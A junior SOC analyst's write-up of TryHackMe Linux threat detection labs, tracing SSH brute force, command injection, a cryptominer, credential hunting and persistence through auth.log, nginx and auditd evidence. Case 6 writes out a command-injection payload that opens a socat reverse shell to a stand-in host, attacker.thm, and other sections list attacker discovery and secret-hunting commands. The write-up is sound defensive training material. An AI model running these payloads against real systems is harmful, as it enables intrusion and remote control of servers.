# Linux attack chain: investigating compromised servers from first login to persistence

> Junior SOC analyst write-up of TryHackMe *Linux Threat Detection 1, 2 and 3* (SOC Level 1 path). Training lab: all hosts, accounts and indicators are simulated. Room answers and flags are left out.

## At a glance

**What I investigated:** eight cases across three Linux labs, covering the full attack lifecycle: getting in, looking around, bringing in tools, escalating, and staying hidden.

**What I found:**
- An SSH brute force that ended with the attacker logged in as root
- A command injection in a public web app, proven down to the exact process
- A discovery alert that turned out to be a legitimate IT script, closed with evidence
- A Dota3 cryptominer running in the background on a breached server
- A reverse shell, a hunt for stored passwords, and three separate persistence backdoors

**Skills shown:** Linux log analysis (`auth.log`, nginx), auditd and process tree analysis, alert triage, telling false positives from real attacks, MITRE ATT&CK mapping, writing detection recommendations.

**Tools:** Linux command line (`cat`, `grep`, `head`, `tail`, `ps`), `/var/log/auth.log`, nginx access log, auditd (`ausearch`)

## How I worked

I treated each task like a ticket in a SOC queue. For every alert I asked the same three questions:

1. **What happened?** Find the first piece of evidence.
2. **Can I prove it?** Follow the trail until the logs show it, not just suggest it.
3. **Is it actually malicious?** Check the context before calling it an attack.

The third question turned out to matter as much as the other two. One of the alerts in this write-up looked like an attack and wasn't.

---

## Stage 1: Getting in

### Case 1: Someone guessing passwords over SSH

SSH is the front door of most internet-facing Linux servers, and many still accept passwords, so it was the first place I looked. Before hunting for anything bad, I wanted to know what normal looked like. After switching to root with `sudo su`, I pulled every successful SSH login:

```bash
cat /var/log/auth.log | grep "sshd" | grep "Accepted"
```

Each `Accepted` line gives the date, username, login method and source IP. From these I found when the `ubuntu` user first logged in, which gave me a baseline to compare anything strange against.

<img width="1861" height="1669" alt="image" src="https://github.com/user-attachments/assets/f260fb1a-e4aa-445c-b39e-c4cadbc585e3" />

Next I checked how far back the log went with `head` and `tail`, then looked at the failures:

```bash
cat /var/log/auth.log | grep "Failed"
```

This is where it got interesting. From one date onwards, several IP addresses kept failing to log in as `root`, `sol`, `roy` and `user`. Nobody mistypes their password from four different usernames. This was a botnet working through common account names and hoping one password was weak.

<img width="2938" height="1666" alt="image" src="https://github.com/user-attachments/assets/e7a8bb48-0b6b-477c-9c56-800d4afb4287" />

A brute force only matters if it works, so I took each attacking IP and checked it against the successful logins:

```bash
cat /var/log/auth.log | grep "Accepted" | grep "<attacker IP>"
```

One of them came back with `Accepted password for root`. The attacker had guessed the root password and walked in with full control of the server. It also told me the server allowed root to log in directly with a password, which should never be the case on an exposed machine.

<img width="2937" height="1666" alt="image" src="https://github.com/user-attachments/assets/4cfa854c-62da-4d4e-a165-45a25f642b8c" />

**Outcome:** confirmed compromise. Brute force followed by a successful root login from the same IP.

### Case 2: A ping tool that ran other commands

SSH wasn't the only thing exposed. The server also ran TryPingMe, a small web app that pings whatever address a user types in. Any public app is a possible way in (MITRE T1190), so I read its web logs:

```bash
cat /var/log/nginx/access.log
grep -iE "cat|\.py" /var/log/nginx/access.log
```

Normal users typed IP addresses into the `host` parameter. One client, `10.14.105.255`, started typing Linux commands instead, such as `;whoami`. That is command injection. The app was running `ping -c 2 [input]` without checking the input, so the `;` ended the ping and let the attacker run anything they liked. They then tried to read the app's own Python source file, probably hoping to find credentials inside.

<img width="1865" height="1669" alt="image" src="https://github.com/user-attachments/assets/675bf983-3f71-4e72-a3a6-be8d81dfee39" />

At this point I had a strong suspicion, but web logs only show what someone *sent*. I wanted proof the commands actually *ran*, so I built a process tree with auditd, starting from the suspicious command and walking up through its parents:

```bash
ausearch -i -x whoami
ausearch -i --pid <whoami's ppid>
ausearch -i --pid <shell's ppid>
```

`whoami` ran as `ubuntu` with no terminal attached (`tty=(none)`), from inside the app's folder, so no admin had typed it. Its parent was `/bin/sh -c ping -c 2 ;whoami`: the injection itself, recorded by the operating system. Its grandparent was the TryPingMe app.

```
systemd (PID 1)
└── python3 /opt/trypingme/main.py
    └── /bin/sh -c ping -c 2 ;whoami
        └── whoami
```

<img width="1858" height="1668" alt="image" src="https://github.com/user-attachments/assets/631ed514-975e-47ba-b9a3-6add47f4a2a2" />

With the app's PID I could also walk back down and list everything it had launched, which showed the program the attacker later used to open a reverse shell:

```bash
ausearch -i --ppid <TryPingMe PID> | grep proctitle
```

**Outcome:** confirmed compromise. The web app was running attacker commands, proven from request to process.

---

## Stage 2: What happens after they get in

### Practice: seeing it from the attacker's side

Before the next alert, I ran the commands an attacker would run on a fresh host, so I would recognise them later:

```bash
systemd-detect-virt
ps aux | grep -Ei 'security|scan|edr|malware'
```

`systemd-detect-virt` shows whether the machine is a virtual machine, which attackers use to avoid sandboxes. Filtering `ps aux`, the list of running processes, for security keywords is how they check whether antivirus or EDR is watching. On this host it picked out an anti-malware binary.

After that, discovery depends on what the attacker wants. Password stealers look for secrets (`find / -name .env`, `history | grep pass`), cryptominers check the hardware (`lscpu`, `free -m`), and botnets scan the network (`ping`, `nc` on port 22). auditd logs all of it. The real skill is deciding who ran it.

### Case 3: A spike in discovery commands

A SIEM alert flagged a burst of discovery commands, starting with `hostname` run by the `itsupport` user. `hostname` on its own is harmless, so the question was why it ran:

```bash
ausearch -i -x hostname
ausearch -i --pid <hostname's ppid> | grep proctitle
```

It had been launched by `bash` running a script called `debug.sh`. A script fingerprinting the host could easily be malware, so I read it before deciding anything:

```bash
cat /home/itsupport/debug.sh
```

The header said it was a system-load check written by IT support, with the author's contact email. The body backed that up: OS details, CPU, uptime, memory, disk usage, and the processes using the most memory and CPU. Those are the same commands a cryptominer uses to size up a server, which is why the alert fired. But the script didn't look for passwords, didn't download anything and didn't touch the network.

<img width="1863" height="1676" alt="image" src="https://github.com/user-attachments/assets/909185cf-d44f-4a95-aa88-e519a8630b12" />
<img width="1870" height="1675" alt="image" src="https://github.com/user-attachments/assets/18304759-6439-4a83-88f3-a57227983942" />
<img width="1864" height="1676" alt="image" src="https://github.com/user-attachments/assets/781d02e1-69d8-4188-b599-bf90ca3d4ada" />
<img width="1858" height="1671" alt="image" src="https://github.com/user-attachments/assets/8de8b36a-b530-4631-a04b-c2ef123b1a46" />




**Outcome:** likely false positive. Before closing it I would confirm with the author that the script is theirs and still used, then tune the rule so this known script stops triggering it. Escalating it as an attack would have wasted the team's time.

### Case 4: Files being downloaded

Automated "Hack and Forget" attacks usually end in one of three ways: a cryptominer, a botnet, or using the server as a proxy. All of them need tools downloaded first (MITRE T1105), and that nearly always means `wget`, `curl` or `scp`. So I checked each one:

```bash
ausearch -i -x wget
ausearch -i -x curl
```

`wget` had pulled down an Elastic file, which is normal for IT setting up log shipping. `curl` had saved a file into `/var/tmp`. Temp folders are a favourite hiding place because anyone can write there and admins rarely look. Same kind of tool, very different context.

**Outcome:** the `curl` download into `/var/tmp` flagged as suspicious; the `wget` download treated as legitimate.

<img width="1871" height="1674" alt="image" src="https://github.com/user-attachments/assets/059e3243-7bf2-4be1-aa1a-a1f944c4a2d3" />
<img width="1860" height="1665" alt="image" src="https://github.com/user-attachments/assets/60b410ed-d9b7-498c-82ab-393862e03c14" />


### Case 5: The Dota3 cryptominer

This case was based on a real campaign: a server infected by Dota3, a known Linux cryptominer. I had a saved `auth.log` and `audit.log` from the incident.

```bash
cat /home/ubuntu/scenario/auth.log | grep "Accepted"
```

The successful SSH logins showed where the attacker got in. The audit log then showed them using `egrep` to search the running processes for three specific EDR products, the same check I had practised myself earlier. Miner kits usually arrive as `.tar.gz` archives, so I searched for that next:

```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep gz
```

That led straight to the miner. A miner only pays if it keeps running after the attacker logs out, and malware launched over SSH often uses `nohup` for exactly that:

```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep nohup
```

It gave me the full command that started the miner in the background.

<img width="1865" height="1669" alt="image" src="https://github.com/user-attachments/assets/dff6f4fb-2c5f-42ab-a142-6939633704ee" />
<img width="1865" height="1671" alt="image" src="https://github.com/user-attachments/assets/a5340b6b-e3de-41be-abbb-abfd52788450" />
<img width="1860" height="1670" alt="image" src="https://github.com/user-attachments/assets/d9af7ebc-5618-45ef-afcc-52a93cf41789" />
<img width="1865" height="1672" alt="image" src="https://github.com/user-attachments/assets/52009d7f-535d-42db-86f0-2b5d6fe36db5" />
<img width="1857" height="1676" alt="image" src="https://github.com/user-attachments/assets/b82380af-3f74-49be-b884-81971dae1df8" />



**Outcome:** confirmed infection. SSH login, security tool check, miner download, miner launched with `nohup`.

---

## Stage 3: The targeted attacker

Botnets usually stop at a miner. A human attacker going after a specific organisation wants more: a proper shell, root access, and a way back in.

### Case 6: A reverse shell

Running commands through a web form is clumsy: messy output, timeouts, no Ctrl+C. Attackers fix that with a reverse shell, where the victim connects out to them and hands over `bash`. To understand what I was looking for, I tried it myself on TryPingMe:

```
127.0.0.1 && whoami
127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh
```

The first confirmed the injection still worked. The second told the server to connect to `attacker.thm` on port 1337 and attach a shell. Then I searched the audit logs from a real incident for the same thing:

```bash
ausearch -i -if /home/ubuntu/scenario/audit.log -x socat
```

There it was: a `socat` reverse shell launched through TryPingMe to an external IP.
<img width="1857" height="1666" alt="image" src="https://github.com/user-attachments/assets/0a01607e-00a6-4dfb-ab1b-9dc83ef5717e" />
<img width="1855" height="1667" alt="image" src="https://github.com/user-attachments/assets/b50fe928-5570-4434-9a8b-eec10446aa26" />
<img width="1856" height="1670" alt="image" src="https://github.com/user-attachments/assets/ab33bccd-0c62-4fca-a6d7-5b9aeb824019" />

![socat reverse shell](screenshots/05-socat-reverse-shell.png)

**Outcome:** confirmed. A real attacker had an interactive shell on the server through the web app.

### Case 7: Looking for a way to root

Web exploits usually land as a low-privilege service account, so the next step is root (MITRE TA0004). There are far too many exploits to write a detection for each one, so I looked at the behaviour around them instead. Attackers often search files for stored passwords first:

```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep pass
```

This found the attacker's own command: `grep -iR pass`, which searches every file under a folder, ignoring case, for anything containing "pass". One password left in a config file can mean root without any exploit at all. To see everything they did in order, I cut the log down to just the commands:

```bash
ausearch -i -if /home/ubuntu/scenario/audit.log | grep "proctitle="
```

Every audit event stores the exact command in its `proctitle` field, so this turned a wall of log lines into a readable timeline of the attacker's session.
<img width="1861" height="1663" alt="image" src="https://github.com/user-attachments/assets/53229409-89e5-49ed-b3bc-c1b87cd17ca9" />
<img width="1861" height="1663" alt="image" src="https://github.com/user-attachments/assets/035ae802-da03-4496-bf7f-c4aadfe1d2e5" />
<img width="1859" height="1659" alt="image" src="https://github.com/user-attachments/assets/07940e28-01bd-4bc9-b45b-debbcf0a9585" />


**Outcome:** credential hunting confirmed, with a full command timeline for the rest of the investigation.

### Case 8: Three ways back in

Linux servers can run for years without a reboot, but an attacker planning to return still leaves backdoors (MITRE TA0003). I found three.

**A fake system service.** Services start automatically at boot, and groups like Sandworm and Kimsuky have hidden malware behind innocent-sounding ones. I looked for changes in the systemd folder and read what I found:

```bash
ausearch -i -f /etc/systemd | grep "service"
cat /etc/systemd/system/<service-name>.service
```

The `ExecStart` line, which names the program a service runs, pointed to the attacker's malware. It would start again on every reboot.

**A new user account.** With SSH open, the simplest backdoor is an account of your own:

```bash
cat /var/log/auth.log | grep -E 'useradd|usermod'
```

A new account had been created and then added to a privileged group.

**A planted SSH key.** This was the hardest one, because a malicious key looks exactly like a normal one, and `echo key >> authorized_keys` only shows up in auditd as `bash`. So instead of watching commands, I watched the file:

```bash
ausearch -i -f /.ssh/authorized_keys
```

Three changes came back, and I had to work out which ones mattered. Two were from `cloud-init`, started by PID 1 at boot with no terminal. That is the standard tool that sets up SSH keys on cloud machines, and the timing matched the VM starting, so I ruled them out. The third was different: root's `authorized_keys` written by `bash` in an interactive session (`tty=pts1`), in append mode (`O_APPEND`), which is exactly what `echo key >> authorized_keys` does. The audit IDs told me who: `auid=ubuntu` is the account that originally logged in, and `uid=root` is the account it was acting as. Someone logged in as `ubuntu`, became root, and planted their key for password-free root access.

<img width="1860" height="1668" alt="image" src="https://github.com/user-attachments/assets/661af74f-9d91-4a9b-ad39-c653255e56bc" />
<img width="1867" height="1673" alt="image" src="https://github.com/user-attachments/assets/5f30dc57-de8b-446f-9d86-9c35224846a2" />


**Outcome:** three persistence mechanisms confirmed. Each would need removing before the server could be trusted again.

### Why this matters

Even in a company that runs mostly Windows, one breached Linux firewall, web server or mail server can open the door to everything else. State-backed groups like Kimsuky have used the same systemd trick I found here, and ransomware groups increasingly target Linux hypervisors, where a handful of physical servers can host hundreds of Windows machines.

---

## Summary

### Attack chain

| Stage | Technique | Evidence |
|---|---|---|
| Initial access | SSH brute force, root login | `Failed` then `Accepted password for root` in `auth.log` |
| Initial access | Command injection in TryPingMe | nginx log, process tree: app → `/bin/sh` → `whoami` |
| Discovery | Security tool and system checks | `ps aux` / `egrep` for EDR, `lscpu`, `free` |
| Ingress tool transfer | Downloads to temp folders | `curl` to `/var/tmp`, miner `.tar.gz` |
| Execution | Miner launched in background | `nohup` command in audit log |
| Command and control | Reverse shell | `socat` launched by TryPingMe |
| Credential access | Password hunting | `grep -iR pass` |
| Persistence | Malicious service | New `.service` file under `/etc/systemd` |
| Persistence | Backdoor account | `useradd` and `usermod` in `auth.log` |
| Persistence | SSH key backdoor | `bash` appending to root's `authorized_keys` |

### MITRE ATT&CK mapping

| Technique | ID |
|---|---|
| Brute Force: Password Guessing | T1110.001 |
| External Remote Services | T1133 |
| Valid Accounts | T1078 |
| Exploit Public-Facing Application | T1190 |
| Command and Scripting Interpreter: Unix Shell | T1059.004 |
| System Owner/User Discovery | T1033 |
| Software Discovery: Security Software Discovery | T1518.001 |
| Virtualization/Sandbox Evasion: System Checks | T1497.001 |
| Ingress Tool Transfer | T1105 |
| Resource Hijacking | T1496 |
| Unsecured Credentials: Credentials in Files | T1552.001 |
| Create or Modify System Process: Systemd Service | T1543.002 |
| Create Account: Local Account | T1136.001 |
| Account Manipulation: SSH Authorized Keys | T1098.004 |

### What I would recommend

- Turn off password and root logins over SSH (`PermitRootLogin no`, keys only), rate-limit failures and limit SSH to known networks.
- Fix web apps so user input never reaches a shell, and run them as dedicated low-privilege users.
- Alert when a web app spawns a shell, or when `socat`, `/dev/tcp` or `pty.spawn` show up in process logs.
- Alert on downloads into `/tmp` or `/var/tmp`, and on `nohup` starting programs from those folders.
- Add auditd file watches on cron files, `/etc/systemd/system`, `/lib/systemd/system` and every `authorized_keys` file.
- Alert on new accounts, and on any account added to `sudo` or another privileged group.
- Keep a list of known admin scripts so their commands can be tuned out of discovery alerts.

## What I learned

- **Prove it, don't assume it.** Web logs made the injection look likely; the process tree proved it. Walking up with `--pid` shows where a command came from, and walking down with `--ppid` shows what it did next.
- **Context decides the verdict.** The same discovery commands were an attack on one server and an IT script on another. Reading the script before escalating saved a false alarm.
- **Attackers live off the land.** Almost everything here used built-in tools like `ps`, `grep`, `curl`, `nohup` and `socat`, so detection is about how and where a tool is used, not the tool itself.
- **Some backdoors hide from process logs.** The planted SSH key only showed up as `bash`. Watching the file caught it, and `auid` versus `uid` showed who was really behind it.
- **Ruling things out is part of the job.** Separating cloud-init's normal key changes from the attacker's was as important as finding the backdoor.
